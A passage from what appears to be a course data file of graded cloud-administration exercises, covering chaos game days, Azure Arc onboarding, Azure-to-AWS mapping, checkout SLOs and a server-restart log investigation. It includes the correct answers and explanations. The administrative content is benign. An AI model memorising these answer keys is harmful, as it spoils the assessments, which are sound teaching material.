            "id": "hyp",
            "label": "Write the hypothesis"
          },
          {
            "id": "stop",
            "label": "Define the stop condition and how to abort"
          },
          {
            "id": "record",
            "label": "Record what happened and fix the weaknesses it exposed"
          },
          {
            "id": "steady",
            "label": "Define the steady state, such as 99.9% of checkouts under 2 seconds"
          },
          {
            "id": "scope",
            "label": "Choose a tagged target and give the experiment a least-privilege identity"
          },
          {
            "id": "run",
            "label": "Run it in non-production on one target for a short time while watching the dashboard"
          }
        ],
        "answer": [
          "steady",
          "hyp",
          "scope",
          "stop",
          "run",
          "record"
        ],
        "explanation": "Lesson 4: the method is scientific. Define normal, state a hypothesis, limit the scope and permissions, set the safety net, start small and then act on the result."
      },
      {
        "id": "template",
        "kind": "multi",
        "lesson": 4,
        "prompt": "What is wrong with the draft experiment template? Choose all that apply.",
        "options": [
          {
            "id": "stop",
            "label": "There is no stop condition"
          },
          {
            "id": "all",
            "label": "It targets every instance tagged env=prod instead of one chaos-ready target"
          },
          {
            "id": "role",
            "label": "The role is administrator access instead of least privilege"
          },
          {
            "id": "hyp",
            "label": "The hypothesis is not written"
          },
          {
            "id": "restart",
            "label": "The instances are never restarted after the duration"
          },
          {
            "id": "tags",
            "label": "It uses tags to choose targets, which is not allowed"
          }
        ],
        "answer": [
          "stop",
          "all",
          "role",
          "hyp",
          "restart"
        ],
        "explanation": "Lesson 4: always define a stop condition, start with one target, use a least-privilege role and write a hypothesis. Using tags to choose targets is good practice, not a mistake."
      },
      {
        "id": "plan",
        "kind": "multi",
        "lesson": 5,
        "prompt": "What must be added to the game day plan before Thursday? Choose all that apply.",
        "options": [
          {
            "id": "abort",
            "label": "Abort criteria, such as real checkout errors above an agreed rate"
          },
          {
            "id": "scribe",
            "label": "A scribe and a facilitator, as well as the commander and communications lead"
          },
          {
            "id": "told",
            "label": "An announcement to support, on-call staff and leadership"
          },
          {
            "id": "loss",
            "label": "A way to measure data lost against the 5-minute target"
          },
          {
            "id": "coach",
            "label": "A plan to coach responders through each step"
          },
          {
            "id": "script",
            "label": "A script of steps everyone has rehearsed"
          }
        ],
        "answer": [
          "abort",
          "scribe",
          "told",
          "loss"
        ],
        "explanation": "Lesson 5: a plan states abort criteria, roles, who has been told and the success measures. Responders should find the failure themselves, so a rehearsed script or coaching turns the game day into a demo."
      },
      {
        "id": "checks",
        "kind": "multi",
        "lesson": 5,
        "prompt": "For a region outage, what should the game day check? Choose all that apply.",
        "options": [
          {
            "id": "traffic",
            "label": "Whether traffic moves to North Europe through Front Door or Traffic Manager"
          },
          {
            "id": "db",
            "label": "Whether the database is promoted or failed over"
          },
          {
            "id": "config",
            "label": "Whether secrets, container images and configuration exist in the second region"
          },
          {
            "id": "rpo",
            "label": "How much data was lost compared with the RPO"
          },
          {
            "id": "zrs",
            "label": "Nothing else, because zone-redundant storage already covers a region loss"
          },
          {
            "id": "debrief",
            "label": "Nothing else, because the failover passing once means it will always work"
          }
        ],
        "answer": [
          "traffic",
          "db",
          "config",
          "rpo"
        ],
        "explanation": "Lesson 5 and 2: a region outage tests traffic, data, supporting configuration and the RPO. Zone redundancy does not protect against region loss, and a passed game day does not stay valid, so schedule it again."
      }
    ]
  },
  {
    path: "cloud-administration",
    module: "hybrid-cloud-and-azure-arc",
    slug: "cloud-manage-on-premises-servers-from-azure",
    ticket: {
      id: "REQ-3060",
      title: "Manage On-Premises Servers from Azure",
      priority: "Normal",
      from: "Marcus Webb, IT Manager",
      request:
        "Two servers cannot move to the cloud yet. Can we still manage and monitor them from one place? Please plan the Azure Arc onboarding, say how we will govern and monitor the servers, and tell the board what Arc will and will not do for us.",
      requirements: [
        "Onboard two servers.",
        "Apply policy.",
        "Enable monitoring.",
        "Explain what Arc does not do.",
        "Complete all nine parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Marcus's note",
        kind: "email",
        body:
          "Subject: The two servers that are staying\n\nHi,\nsrv-fs01 holds 6 TB of drawings and the branch link is slow, so it stays in the building. srv-erp01 runs a legacy ERP the vendor will not support in the cloud before its next major release. I want both in Azure for inventory, tags, policy and monitoring, without opening anything inbound on the firewall. One of the directors keeps saying this makes us \"multi-cloud\" and another thinks Arc will move the ERP for us.\nThanks, Marcus",
      },
      {
        id: "inventory",
        title: "On-premises inventory",
        kind: "table",
        body:
          "Server | OS | Role | Why it stays | Outbound internet\nsrv-fs01 | Windows Server | File server | Large local data, slow WAN | Yes, through the proxy\nsrv-erp01 | Linux | Legacy ERP | Vendor does not support cloud | Yes, HTTPS only",
      },
      {
        id: "addresses",
        title: "Address plan",
        kind: "table",
        body:
          "Network | Range | Status\nHead office LAN | 10.10.0.0/16 | In use\nBranch office | 192.168.50.0/24 | In use\nAzure hub virtual network | not chosen yet | Planned for the site-to-site VPN",
      },
      {
        id: "workspace",
        title: "Monitoring check after onboarding (test run)",
        kind: "log",
        body:
          "Extension: AzureMonitorWindowsAgent on srv-fs01   Provisioning state: Succeeded\nData collection rule associated: none\nHeartbeat query, last 15 minutes: no results",
      },
    ],
    parts: [
      {
        id: "hybrid-or-multi",
        kind: "single",
        lesson: 1,
        prompt: "A director says keeping two servers on-premises while using Azure makes the company \"multi-cloud\". What is the correct term?",
        options: [
          { id: "a", label: "Hybrid cloud: on-premises infrastructure and a public cloud used together. Multi-cloud means more than one cloud provider." },
          { id: "b", label: "Multi-cloud, because on-premises servers count as a second cloud." },
          { id: "c", label: "A failed migration, because everything should be in Azure." },
          { id: "d", label: "A private cloud, because the servers are inside the building." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: hybrid mixes on-premises with cloud, while multi-cloud uses more than one cloud provider. Staying hybrid is often a deliberate design, not a failed migration.",
      },
      {
        id: "reasons-to-stay",
        kind: "multi",
        lesson: 1,
        prompt: "Which reasons from Marcus's note and the inventory are real reasons to keep a server on-premises for now? Choose all that apply.",
        options: [
          { id: "a", label: "The vendor does not support the ERP in the cloud yet" },
          { id: "b", label: "The file server holds a large amount of data and the branch link is slow" },
          { id: "c", label: "Hybrid is always cheaper than any cloud service" },
          { id: "d", label: "Arc will move the servers to Azure automatically later" },
        ],
        answer: ["a", "b"],
        explanation:
          "Lesson 1: an unsupported legacy application and heavy local data with a slow WAN are real reasons. Hybrid is not automatically cheaper, and Arc manages machines where they are; it does not move them.",
      },
      {
        id: "firewall",
        kind: "single",
        lesson: 2,
        prompt: "Marcus does not want any inbound firewall rule. What does the Connected Machine agent need?",
        options: [
          { id: "a", label: "Outbound HTTPS (port 443) to Azure, optionally through a proxy; no inbound rule" },
          { id: "b", label: "An inbound rule on port 3389 from the Azure datacentre" },
          { id: "c", label: "A site-to-site VPN before the agent can connect" },
          { id: "d", label: "An inbound rule on port 22 so Azure can reach the server" },
        ],
        answer: "a",
        explanation:
          "Lesson 2: the agent makes outbound HTTPS connections to Azure, so no inbound rule is needed, and `azcmagent check` tests that connectivity. A VPN is not required for Arc (lesson 4).",
      },
      {
        id: "onboarding-order",
        kind: "order",
        lesson: 2,
        prompt: "Put the onboarding of srv-fs01 in a sensible order.",
        items: [
          { id: "verify", label: "List the machines in the resource group with `az connectedmachine list`" },
          { id: "run", label: "Run the onboarding script on the server from an elevated prompt (it runs `azcmagent connect`)" },
          { id: "register", label: "Register the Microsoft.HybridCompute, Microsoft.GuestConfiguration and Microsoft.HybridConnectivity resource providers" },
          { id: "show", label: "Check the agent on the server with `azcmagent show`" },
          { id: "generate", label: "Generate the onboarding script in the portal under Azure Arc > Machines" },
        ],
        answer: ["register", "generate", "run", "show", "verify"],
        explanation:
          "Lesson 2: register the resource providers once per subscription, generate the onboarding script, run it on the server, check the agent locally with `azcmagent show`, then confirm the machine appears in Azure.",
      },
      {
        id: "onboarding-role",
        kind: "single",
        lesson: 2,
        prompt: "A contractor will onboard servers with a script. Which identity should the script use?",
        options: [
          { id: "a", label: "A service principal with the Azure Connected Machine Onboarding role" },
          { id: "b", label: "The Global Administrator's own account" },
          { id: "c", label: "An Owner assignment on the whole subscription" },
          { id: "d", label: "No identity; Arc onboarding needs none" },
        ],
        answer: "a",
        explanation:
          "Lesson 2: the Azure Connected Machine Onboarding role lets an identity add machines without letting it manage everything else, and a service principal avoids signing in by hand on every server.",
      },
      {
        id: "governance",
        kind: "table",
        lesson: 3,
        prompt: "Choose the Azure feature that meets each governance need once the servers are Arc-enabled.",
        columns: ["Feature to use"],
        rows: [
          { id: "tag", label: "Require an owner tag on the server resources", cells: [{ id: "tag-c", column: "Feature to use" }] },
          { id: "baseline", label: "Audit security settings inside the operating system", cells: [{ id: "baseline-c", column: "Feature to use" }] },
          { id: "logs", label: "Send logs to a Log Analytics workspace", cells: [{ id: "logs-c", column: "Feature to use" }] },
          { id: "patch", label: "Assess and schedule patching", cells: [{ id: "patch-c", column: "Feature to use" }] },
        ],
        options: [
          { id: "policy", label: "Azure Policy" },
          { id: "mc", label: "Azure Machine Configuration" },
          { id: "ama", label: "Azure Monitor Agent with a data collection rule" },
          { id: "um", label: "Azure Update Manager" },
          { id: "er", label: "ExpressRoute" },
        ],
        answer: { "tag-c": "policy", "baseline-c": "mc", "logs-c": "ama", "patch-c": "um" },
        explanation:
          "Lesson 3: Azure Policy covers resource-level rules such as tags, Machine Configuration audits settings inside the machine, the Azure Monitor Agent with a data collection rule collects logs, and Update Manager assesses and schedules patching. ExpressRoute is a network connection, not governance.",
      },
      {
        id: "no-data",
        kind: "single",
        lesson: 3,
        prompt: "In the monitoring check, the extension installed but the heartbeat query returns nothing. What is the most likely missing step?",
        options: [
          { id: "a", label: "A data collection rule associated with the machine, so the agent knows what to collect and where to send it" },
          { id: "b", label: "A second ExpressRoute circuit" },
          { id: "c", label: "Moving srv-fs01 to Azure" },
          { id: "d", label: "A Deny policy on the resource group" },
        ],
        answer: "a",
        explanation:
          "Lesson 3: installing the monitoring extension without a data collection rule is a common mistake, and no data arrives. Lesson 5 adds that you confirm monitoring by checking for a recent heartbeat in the workspace.",
      },
      {
        id: "address-range",
        kind: "single",
        lesson: 4,
        prompt: "The Azure hub virtual network will connect to the office over a site-to-site VPN. Which range can it use?",
        options: [
          { id: "a", label: "10.20.0.0/16" },
          { id: "b", label: "10.10.0.0/16" },
          { id: "c", label: "10.10.200.0/24" },
          { id: "d", label: "192.168.50.0/24" },
        ],
        answer: "a",
        explanation:
          "Lesson 4: address ranges must not overlap. 10.10.0.0/16 is the head office LAN, 10.10.200.0/24 sits inside it, and 192.168.50.0/24 is the branch. 10.20.0.0/16 overlaps none of them.",
      },
      {
        id: "arc-limits",
        kind: "multi",
        lesson: 5,
        prompt: "Marcus asks what to tell the board. Which things does Azure Arc NOT do? Choose all that apply.",
        options: [
          { id: "a", label: "Migrate the ERP workload to Azure" },
          { id: "b", label: "Replace backup for the file server" },
          { id: "c", label: "Manage the physical hardware" },
          { id: "d", label: "Show the servers in Azure inventory with tags" },
        ],
        answer: ["a", "b", "c"],
        explanation:
          "Lesson 5: Arc does not migrate a workload, replace a backup, make a server highly available or manage the hardware. Inventory and tags are exactly what it does provide.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "multi-cloud-and-vendor-strategy",
    slug: "translate-an-azure-design-to-aws",
    ticket: {
      id: "REQ-3061",
      title: "Translate an Azure Design to AWS",
      priority: "Normal",
      from: "Olivia Grant, Head of E-commerce",
      request:
        "The partner we are merging with is on AWS. How do our services map across? I need a mapping I can show their team, an honest view of where we are tied to Azure, and a recommendation on whether we should run both clouds.",
      requirements: [
        "Map compute, network, storage and identity.",
        "Note differences.",
        "Flag gaps.",
        "Complete all nine parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Olivia's note",
        kind: "email",
        body:
          "Subject: Merging with an AWS shop\n\nHi,\nTheir team lives in AWS and ours lives in Azure. Before the first joint meeting I want a service map, and I want to know how stuck we are. Someone told me that because we use Terraform our code works on any cloud. Another person wants us to run everything in both clouds \"for safety\". Please tell me what is true.\nThanks, Olivia",
      },
      {
        id: "inventory",
        title: "Azure resources in use (az resource list, summarised)",
        kind: "table",
        body:
          "Job | Azure service\nVirtual machines for the web shop | Virtual Machines\nProduct images and invoices | Blob Storage\nPrivate network | Virtual Network\nOrders database | Azure SQL Database\nAPI keys and certificates | Key Vault\nMetrics and alerts | Azure Monitor\nContainers for the search service | Azure Kubernetes Service",
      },
      {
        id: "lockin",
        title: "Where we are tied to Azure",
        kind: "table",
        body:
          "Situation | Detail\nCheckout events are handled by a service only Azure offers | Rewrite needed to move\n40 TB of invoices in Blob Storage | Exporting it takes weeks and egress is charged\nOnly two engineers have ever used a cloud other than Azure | The team knows one platform\nA three-year reserved capacity purchase | Cancelling early costs money",
      },
      {
        id: "networks",
        title: "Proposed network plan",
        kind: "table",
        body:
          "Cloud | Network | Address range\nAzure | Production | 10.10.0.0/16\nAWS (partner) | Production | 10.10.0.0/16",
      },
    ],
    parts: [
      {
        id: "which-account",
        kind: "single",
        lesson: 1,
        prompt: "On day one you are given access to the partner's AWS environment. What do you do before changing anything?",
        options: [
          { id: "a", label: "Run `aws sts get-caller-identity` to confirm which account and identity you are using" },
          { id: "b", label: "Run `az account show`, because it works on every cloud" },
          { id: "c", label: "Start creating resources and check the bill later" },
          { id: "d", label: "Assume it is the same as an Azure resource group" },
        ],
        answer: "a",
        explanation:
          "Lesson 1: check which account, subscription or project you are in before you change anything, and use that provider's own tool. `az account show` reports Azure, not AWS.",
      },
      {
        id: "grouping",
        kind: "table",
        lesson: 1,
        prompt: "The unit that holds resources and is billed is an Azure subscription. Pick the matching unit on each of the other two providers.",
        columns: ["AWS", "Google Cloud"],
        rows: [{ id: "sub", label: "Azure subscription", cells: [{ id: "sub-aws", column: "AWS" }, { id: "sub-gcp", column: "Google Cloud" }] }],
        options: [
          { id: "account", label: "Account" },
          { id: "project", label: "Project" },
          { id: "rg", label: "Resource group" },
          { id: "folder", label: "Folder" },
        ],
        answer: { "sub-aws": "account", "sub-gcp": "project" },
        explanation:
          "Lesson 1: Azure uses subscriptions, AWS uses accounts and Google Cloud uses projects. None of them is the same thing as an Azure resource group.",
      },
      {
        id: "service-map",
        kind: "table",
        lesson: 2,
        prompt: "Build the AWS column of the service map by job, using the Azure inventory.",
        columns: ["AWS service"],
        rows: [
          { id: "vm", label: "Virtual Machines", cells: [{ id: "vm-c", column: "AWS service" }] },
          { id: "blob", label: "Blob Storage", cells: [{ id: "blob-c", column: "AWS service" }] },
          { id: "vnet", label: "Virtual Network", cells: [{ id: "vnet-c", column: "AWS service" }] },
          { id: "sql", label: "Azure SQL Database", cells: [{ id: "sql-c", column: "AWS service" }] },
          { id: "kv", label: "Key Vault (secrets)", cells: [{ id: "kv-c", column: "AWS service" }] },
          { id: "monitor", label: "Azure Monitor", cells: [{ id: "monitor-c", column: "AWS service" }] },
          { id: "aks", label: "Azure Kubernetes Service", cells: [{ id: "aks-c", column: "AWS service" }] },
        ],
        options: [
          { id: "ec2", label: "EC2" },
          { id: "s3", label: "S3" },
          { id: "vpc", label: "VPC" },
          { id: "rds", label: "RDS" },
          { id: "sm", label: "Secrets Manager" },
          { id: "cw", label: "CloudWatch" },
          { id: "eks", label: "EKS" },
          { id: "lambda", label: "Lambda" },
        ],
        answer: { "vm-c": "ec2", "blob-c": "s3", "vnet-c": "vpc", "sql-c": "rds", "kv-c": "sm", "monitor-c": "cw", "aks-c": "eks" },
        explanation:
          "Lesson 2: map by the job to be done. Virtual Machines are EC2, Blob Storage is S3, a Virtual Network is a VPC, Azure SQL Database is RDS, Key Vault's secrets map to Secrets Manager, Azure Monitor is CloudWatch and AKS is EKS. Lambda is the Functions equivalent, which this inventory does not use.",
      },
      {
        id: "partial-match",
        kind: "single",
        lesson: 2,
        prompt: "The map says Key Vault equals Secrets Manager. What else should that row record?",
        options: [
          { id: "a", label: "The differences, such as the different access policy model, and whether it is a direct match, a partial match or a gap" },
          { id: "b", label: "Nothing; equal names mean equal features" },
          { id: "c", label: "Only the price of each service" },
          { id: "d", label: "The logo of each provider" },
        ],
        answer: "a",
        explanation:
          "Lesson 2: an equivalent is rarely identical, so record the difference for every pair and mark each row direct, partial or gap. Treating a partial match as a direct one is a listed mistake.",
      },
      {
        id: "lockin-kinds",
        kind: "table",
        lesson: 3,
        prompt: "Name the kind of lock-in in each situation from Olivia's evidence.",
        columns: ["Kind of lock-in"],
        rows: [
          { id: "events", label: "Checkout events use a service only Azure offers", cells: [{ id: "events-c", column: "Kind of lock-in" }] },
          { id: "data", label: "40 TB of invoices would take weeks to export, with egress charged", cells: [{ id: "data-c", column: "Kind of lock-in" }] },
          { id: "team", label: "Only two engineers have used any other cloud", cells: [{ id: "team-c", column: "Kind of lock-in" }] },
          { id: "reserved", label: "A three-year reserved capacity purchase", cells: [{ id: "reserved-c", column: "Kind of lock-in" }] },
        ],
        options: [
          { id: "technical", label: "Technical" },
          { id: "data", label: "Data" },
          { id: "skills", label: "Skills" },
          { id: "contractual", label: "Contractual" },
        ],
        answer: { "events-c": "technical", "data-c": "data", "team-c": "skills", "reserved-c": "contractual" },
        explanation:
          "Lesson 3: lock-in is technical (a service only one provider offers), data (volume and egress), skills (the team knows one platform) or contractual (committed spend).",
      },
      {
        id: "terraform",
        kind: "single",
        lesson: 3,
        prompt: "Someone says that because the company uses Terraform, the code will run on AWS unchanged. What is the accurate reply?",
        options: [
          { id: "a", label: "Terraform works with many providers, but the resource definitions are provider specific, so the code still has to be rewritten for AWS" },
          { id: "b", label: "That is true; Terraform code is fully portable" },
          { id: "c", label: "Terraform only works on Azure" },
          { id: "d", label: "Terraform removes all lock-in, including data egress" },
        ],
        answer: "a",
        explanation:
          "Lesson 3: a multi-provider tool does not make the code itself portable, because an `azurerm_storage_account` is still an Azure resource. Believing otherwise is a listed mistake.",
      },
      {
        id: "good-reasons",
        kind: "multi",
        lesson: 4,
        prompt: "Which are good reasons to use more than one cloud? Choose all that apply.",
        options: [
          { id: "a", label: "An acquisition brings a second cloud, as in this merger" },
          { id: "b", label: "A customer or regulator requires a specific provider" },
          { id: "c", label: "A required service exists on only one provider" },
          { id: "d", label: "\"To avoid lock-in\" with no plan for how" },
          { id: "e", label: "\"To get the best price\" when running two platforms costs more than the saving" },
        ],
        answer: ["a", "b", "c"],
        explanation:
          "Lesson 4: an acquisition, a required provider and a service that exists on only one provider are good reasons. Avoiding lock-in without a plan, or chasing price when two platforms cost more to run, are weak ones.",
      },
      {
        id: "overlap",
        kind: "single",
        lesson: 4,
        prompt: "The network plan joins the two production networks. What is the problem, and what should happen first?",
        options: [
          { id: "a", label: "Both use 10.10.0.0/16, so they cannot route to each other; change one range before connecting them" },
          { id: "b", label: "Nothing is wrong; identical ranges are required for a VPN" },
          { id: "c", label: "AWS cannot use private address ranges" },
          { id: "d", label: "Connect them first and fix the clash afterwards" },
        ],
        answer: "a",
        explanation:
          "Lesson 4: overlapping address space prevents routing between networks, so check for it before connecting them. Discovering it after the VPN is built is a listed mistake.",
      },
      {
        id: "learn-order",
        kind: "order",
        lesson: 5,
        prompt: "Olivia's team will learn AWS by repeating the exercise they already know from Azure. Put it in order.",
        items: [
          { id: "delete", label: "Delete everything and check the cost" },
          { id: "vm", label: "Launch a small virtual machine on that network" },
          { id: "network", label: "Create a network" },
          { id: "logs", label: "Turn on logs" },
          { id: "role", label: "Assign a least-privilege role" },
          { id: "file", label: "Store a file" },
        ],
        answer: ["network", "vm", "file", "role", "logs", "delete"],
        explanation:
          "Lesson 5: the repeatable exercise is create a network, launch a small VM, store a file, assign a least-privilege role, turn on logs, then delete everything and watch the cost, because defaults and free allowances differ on a new platform.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "application-observability-and-slos",
    slug: "set-slos-for-the-checkout-service",
    ticket: {
      id: "REQ-3045",
      title: "Set SLOs for the Checkout Service",
      priority: "Normal",
      from: "Dana Whitfield, Head of Product",
      request:
        "Leadership keeps asking how reliable checkout really is, and today the only answer is that the servers look fine. Please define the indicators and objectives for checkout, work out how much of the error budget we have used, and tell me what we do when it runs out.",
      requirements: [
        "Use the evidence on this page: Dana's note, the 30-day checkout figures, the incident hour and the trace of a slow order.",
        "Complete all seven parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Dana's note",
        kind: "email",
        body:
          "Subject: Is checkout reliable or not?\n\nHi,\nThe board wants one number for checkout reliability. Our dashboard shows CPU at 35% and average response time of 180 ms, so I told them it is fine. Then support said customers complained about failed payments last Tuesday. I would like a target everyone agrees on, and a rule for when we stop shipping features to fix reliability. Engineering suggested 100%, which sounds safest to me.\nThanks, Dana",
      },
      {
        id: "figures",
        title: "Checkout requests, last 30 days (workspace-based Application Insights, AppRequests)",
        kind: "table",
        body:
          "Measure | Count\nAll checkout requests | 4,100,000\nRejected by the app with 4xx (bad card number, empty basket) | 100,000\nValid requests (everything else) | 4,000,000\nFailed with a 5xx error | 2,800\nPlanned maintenance 5xx (already excluded from the count above) | 0\n\nLatency, valid requests: average 180 ms, p95 1,450 ms, share under 400 ms: 91%",
      },
      {
        id: "incident",
        title: "Last Tuesday, 14:00 to 15:00 UTC",
        kind: "log",
        body:
          "Checkout 5xx rate for the hour: 1.44%\nThe availability objective under discussion allows 0.1% failures over 30 days (720 hours).\nNo alert fired: the CPU alert threshold is 90%, and CPU peaked at 48%.",
      },
      {
        id: "trace",
        title: "End-to-end transaction for one slow order (operation ID 4bda799d)",
        kind: "table",
        body:
          "Service (cloud role) | Operation | Duration\nshop-web | POST /checkout | 4.2 s\nshop-api | POST /orders | 3.9 s\norders-sql | SELECT ... FROM Stock (dependency) | 3.7 s\n\nNo spans appear for payment-worker, although the order was published to a queue for it. Support says the payment ran. The worker's own logs show a different operation ID.",
      },
    ],
    parts: [
      {
        id: "where",
        kind: "single",
        lesson: 1,
        prompt: "Checkout is instrumented with the Azure Monitor OpenTelemetry Distro. Where do you query the request counts and failures to build the SLI?",
        options: [
          { id: "a", label: "The AppRequests table in the Log Analytics workspace behind the Application Insights resource, with KQL." },
          { id: "b", label: "The Azure Monitor workspace used for managed Prometheus." },
          { id: "c", label: "The VM CPU metric on the web servers." },
          { id: "d", label: "The activity log of the resource group." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: workspace-based Application Insights stores requests, dependencies and exceptions in tables such as AppRequests, which you query with KQL. Prometheus metrics live in a separate Azure Monitor workspace, and CPU or the activity log say nothing about whether orders succeeded.",
      },
      {
        id: "trace",
        kind: "multi",
        lesson: 2,
        prompt: "Read the trace. Which statements are true? Choose all that apply.",
        options: [
          { id: "a", label: "Most of the time is spent in one SQL query on the stock table, so that is where to look first." },
          { id: "b", label: "The payment-worker spans are missing because the trace context was not carried inside the queue message, so the worker started a new trace." },
          { id: "c", label: "Adding more web servers will fix the 4.2 seconds." },
          { id: "d", label: "Setting a cloud role name on each service is what makes shop-web, shop-api and payment-worker appear as separate boxes on the Application Map." },
        ],
        answer: ["a", "b", "d"],
        explanation:
          "Lesson 2: 3.7 of the 3.9 seconds is the SQL dependency, so the database query is the lead. A different operation ID in the worker means the context was dropped at the queue and must be propagated in the message. Role names label the map. More web servers do nothing for time spent waiting on SQL.",
      },
      {
        id: "sli",
        kind: "single",
        lesson: 3,
        prompt: "Which availability SLI describes what customers experience at checkout?",
        options: [
          { id: "a", label: "The share of web server minutes with CPU under 90%." },
          { id: "b", label: "Valid checkout requests that return a status below 500, divided by all valid checkout requests." },
          { id: "c", label: "The average response time of the checkout page." },
          { id: "d", label: "The number of servers that are running." },
        ],
        answer: "b",
        explanation:
          "Lesson 3: an SLI is a ratio of good events to valid events, from the user's point of view. CPU and server counts are causes, not experience, and an average is a latency figure, not availability. The 4xx rejections are not valid events, so they stay out of both sides of the ratio.",
      },
      {
        id: "budget",
        kind: "table",
        lesson: 3,
        prompt: "Fill in the position against a 99.9% objective over the 30 days in the figures.",
        columns: ["Measure", "Value"],
        rows: [
          { id: "sli", label: "Measured availability (to two decimals)", cells: [{ id: "sli", column: "Value" }] },
          { id: "allowed", label: "Failures the objective allows", cells: [{ id: "allowed", column: "Value" }] },
          { id: "spent", label: "Share of the error budget spent", cells: [{ id: "spent", column: "Value" }] },
        ],
        options: [
          { id: "o1", label: "99.93%" },
          { id: "o2", label: "99.90%" },
          { id: "o3", label: "4,000" },
          { id: "o4", label: "2,800" },
          { id: "o5", label: "70%" },
          { id: "o6", label: "30%" },
        ],
        answer: { sli: "o1", allowed: "o3", spent: "o5" },
        explanation:
          "Lesson 3: (4,000,000 - 2,800) / 4,000,000 = 99.93%. The budget is 0.1% of 4,000,000 = 4,000 failures. 2,800 of 4,000 is 70% spent, so 30% remains. The 100,000 rejected 4xx requests are not valid events and are left out.",
      },
      {
        id: "burn",
        kind: "single",
        lesson: 3,
        prompt: "In last Tuesday's hour the 5xx rate was 1.44% against an allowance of 0.1%. What was the burn rate, and about how much of the 30-day budget did that one hour use?",
        options: [
          { id: "a", label: "A burn rate of 1.44, using about 0.2% of the budget." },
          { id: "b", label: "A burn rate of 14.4, using about 2% of the budget." },
          { id: "c", label: "A burn rate of 14.4, using about 14% of the budget." },
          { id: "d", label: "A burn rate of 144, using the whole budget." },
        ],
        answer: "b",
        explanation:
          "Lesson 3: burn rate is the actual failure rate divided by the allowed rate, 1.44 / 0.1 = 14.4. A 30-day window has 720 hours, so one hour at 14.4 uses 14.4 / 720 = 2% of the budget. An alert on burn rate would have caught this hour, which the CPU alert never could.",
      },
      {
        id: "cardinality",
        kind: "single",
        lesson: 4,
        prompt: "The platform team plans managed Prometheus on the AKS cluster for a checkout request counter, and wants a customer_id label on it \"for debugging\". What do you advise?",
        options: [
          { id: "a", label: "Add it. Labels are free." },
          { id: "b", label: "Do not add it. Each distinct customer creates its own time series, so cardinality and cost grow without limit. Keep customer detail in traces and logs instead." },
          { id: "c", label: "Add it, then move the metrics into the Log Analytics workspace to save money." },
          { id: "d", label: "Add it only on Fridays." },
        ],
        answer: "b",
        explanation:
          "Lesson 4: a label with many distinct values multiplies the number of time series. Per-customer detail belongs in traces and logs, and the metrics stay low-cardinality, such as status code or route. Managed Prometheus data lives in the Azure Monitor workspace, not Log Analytics.",
      },
      {
        id: "kql",
        kind: "multi",
        lesson: 5,
        prompt: "You are building the SLO workbook. Which choices are right? Choose all that apply.",
        options: [
          { id: "a", label: "Report latency with percentile(DurationMs, 95), because the 180 ms average hides the slow tail." },
          { id: "b", label: "Count failures with countif(Success == false) in the same summarize, grouped by bin(TimeGenerated, 5m)." },
          { id: "c", label: "Guard the percentage so a time bin with zero requests does not divide by zero." },
          { id: "d", label: "Use the average duration as the latency SLI because it is simpler to explain." },
        ],
        answer: ["a", "b", "c"],
        explanation:
          "Lesson 5: percentiles show the slow tail (p95 is 1,450 ms against a 180 ms average), summarize with countif and bin turns events into a time series, and an empty bin needs a guard. The same query can feed a log alert. The average is the wrong latency measure.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "log-analytics-and-querying",
    slug: "find-who-restarted-the-server",
    ticket: {
      id: "INC-3044",
      title: "Find Who Restarted the Server",
      priority: "High",
      from: "Marcus Webb, IT Manager",
      request:
        "The ERP server went down at 2am. Was it us, Windows updates, or the platform? I need the exact time and cause, the query you used, and what we should change.",
      requirements: [
        "Use the activity log and the operating system logs together.",
        "Give the exact time and cause, backed by evidence.",
        "Include the query used.",
        "Recommend a fix.",
      ],
    },
    evidence: [
      {
        id: "ticket",
        title: "Marcus's message",
        kind: "email",
        body:
          "Subject: ERP down at 2am\n\nvm-erp01 (Windows Server, resource group rg-erp, workspace law-prod-uks) dropped off monitoring around 02:00 UTC and was back by 02:08. Finance lost a batch run. Nobody on the team says they restarted it. Board wants to know if it was a person, Windows updates or Azure.\nMarcus",
      },
      {
        id: "activity",
        title: "AzureActivity for rg-erp, 01:30 to 02:30 UTC",
        kind: "log",
        body:
          "TimeGenerated  Caller                 OperationNameValue                                  Status\n01:41          ana.admin@example.com  MICROSOFT.COMPUTE/VIRTUALMACHINES/WRITE             Succeeded (tag change on vm-erp02)\n01:58          (none in this window)  MICROSOFT.COMPUTE/VIRTUALMACHINES/RESTART/ACTION    -\n02:12          raj.admin@example.com  MICROSOFT.COMPUTE/VIRTUALMACHINES/READ              Succeeded\n\nNo restart, power off or deallocate operation was recorded against vm-erp01 in this window.\nResource Health for vm-erp01: Available all night. No platform or maintenance event.",
      },
      {
        id: "guest",
        title: "Event table for vm-erp01 (System log), last 24 hours",
        kind: "log",
        body:
          "TimeGenerated  EventID  Description\n02:01:12       1074     The process C:\\Windows\\System32\\svchost.exe has initiated the restart of computer vm-erp01 on behalf of user NT AUTHORITY\\SYSTEM for the following reason: Operating System: Recovery (Planned)\n02:01:14       19       Windows Update client: Installation Successful: Windows successfully installed the following update: 2026-11 Cumulative Update\n02:05:40       6005     The Event log service was started.\n\nNo events 41 or 6008 in this window.",
      },
      {
        id: "setup",
        title: "Current logging setup",
        kind: "table",
        body:
          "Item | Setting\nSubscription diagnostic setting for the activity log | None. Portal keeps 90 days.\nGuest OS logs | Azure Monitor Agent with a data collection rule, System log sent to law-prod-uks\nlaw-prod-uks retention | 30 days\nAWS test account | CloudWatch log group /app/erp-test is on never expire",
      },
    ],
    parts: [
      {
        id: "where",
        kind: "single",
        lesson: 1,
        prompt: "Marcus asks whether a person restarted the VM from the portal, CLI or a script. Which log answers that?",
        options: [
          { id: "a", label: "The activity log (AzureActivity), which records control-plane operations such as restart and who called them." },
          { id: "b", label: "The Windows Application log inside the VM." },
          { id: "c", label: "The SigninLogs table." },
          { id: "d", label: "Resource logs of the storage account." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: the activity log records who created, restarted or deleted what at the control plane. Guest logs cover what happens inside the VM and sign-in logs cover sign-ins, so neither shows a portal restart on its own.",
      },
      {
